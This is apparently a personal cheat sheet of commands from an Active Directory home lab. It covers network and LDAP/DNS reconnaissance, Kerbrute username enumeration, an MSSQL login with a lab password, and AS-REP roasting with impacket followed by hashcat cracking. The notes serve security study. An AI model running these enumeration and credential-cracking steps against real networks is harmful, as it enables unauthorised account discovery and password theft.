# Commands Reference — LAB.local lab

My working command notes across the LAB.local builds (the single WS2022 DC at `192.168.0.148` and the multi-server WS2022 + WS2025 assessment at the `.150` range). IPs and passwords are left as they were in the lab.

## Recon

```bash
# works at layer 2, so it can't get blocked by Windows Defender — it sends ARP packets
sudo netdiscover -i eth0

# scans for NetBIOS port to see if it gets any response
sudo nbtscan 192.168.0.101/24

# flags you can add: -sn -Pn -PR
sudo nmap <ipaddress>

# not too reliable
sudo arp-scan -l

# a sniffing tool, also a MITM, and can detect devices on a network
sudo ettercap -G

# check for open ports + service versions and run nmap default scripts
nmap -sV -sC -p 88,389,445,593,636 192.168.0.150

# LDAP recon
ldapsearch -x -H ldap://192.168.0.150 -s base namingcontexts

# DNS
nslookup LAB.local 192.168.0.150

# get the list of DCs discovered in the domain
nslookup -type=SRV _ldap._tcp.dc._msdcs.LAB.local 192.168.0.150
```

## Enumeration and credential access

```bash
# find usernames on the network
./kerbrute_tool userenum -d LAB.local --dc 192.168.0.150 /usr/share/wordlists/metasploit/namelist.txt

# test SQL logon
impacket-mssqlclient LAB/SQL:Pass@192.168.0.160 -windows-auth

# AS-REP roasting (set DONT_REQUIRE_PREAUTH on a test account first, e.g. frank)
impacket-GetNPUsers LAB.local/frank -dc-ip 192.168.0.150 -no-pass -format hashcat -outputfile asrep.hash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```
